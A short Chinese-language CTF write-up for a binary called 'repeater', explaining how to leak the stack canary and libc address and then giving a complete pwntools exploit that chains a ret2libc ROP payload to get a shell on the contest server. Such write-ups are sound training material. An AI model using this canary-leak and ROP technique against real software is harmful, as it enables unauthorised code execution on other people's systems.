

# 靠着自己的努力一步步pwn掉了

# 题目解析

这道题主要就是要绕过canary
由于puts要读到\x00或者\n才停止，又因为canary末两位一定为00，所以由于是小端序，第一个字节必定是\x00，这也是为什么读入40字节数据后puts仍然不能泄露canary的原因，因为被\x00截断了

这里的做法是先多覆盖一个字节，把canary的\x00覆盖掉，这样就可以泄露了，泄露出来后再在开始加上\x00就可以了

然后再泄露got地址获得libc版本号，接着得到对应的偏移就可以成功地getshell了


# exp

```python
from pwn import *

context(arch='amd64',os='linux',log_level='debug')

# p=process('./repeater')
p=remote("4a4d46a42b26c1e66a370ad7.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./repeater')

rdi_ret = 0x0000000000400933

payload=cyclic(0x30-0x7)
p.recvuntil(b'What do you want me to repeat with you? Please enter it to me:')
# gdb.attach(p)
p.send(payload)
print(p.recv(41))
leak_cananry=u64(b'\x00'+p.recv(7))
print(hex(leak_cananry))

p.recvuntil(b'Do you want to continue?')
p.sendline(b'0')

p.recvuntil(b'What do you want me to repeat with you? Please enter it to me:')
payload=cyclic(40)+p64(leak_cananry)+p64(0xdeadbeaf)
payload+=p64(rdi_ret)+p64(e.got['puts'])+p64(e.plt['puts'])+p64(0x4007D9)
# gdb.attach(p)
p.send(payload)
p.recvuntil(b'Do you want to continue?')
p.sendline(b'10')
p.recvuntil(b'stupid!!!')
leak=u64(p.recv()[1:7].ljust(8,b'\x00'))
print(hex(leak))  	

payload=cyclic(0x30-0x7)
# gdb.attach(p)
p.send(payload)
print(p.recv(41))
leak_cananry=u64(b'\x00'+p.recv(7))
print(hex(leak_cananry))

p.recvuntil(b'Do you want to continue?')
p.sendline(b'0')

libc_base=leak-0x06f6a0
print(hex(libc_base))
str_bin_sh = 0x18ce57+libc_base
system = 0x0453a0+libc_base

p.recvuntil(b'What do you want me to repeat with you? Please enter it to me:')
payload=cyclic(40)+p64(leak_cananry)+p64(0xdeadbeaf)
payload+=p64(rdi_ret)+p64(str_bin_sh)+p64(system)+p64(leak+0x0f7350)
# gdb.attach(p)
p.send(payload)
p.recvuntil(b'Do you want to continue?')
p.sendline(b'10')

p.interactive()

```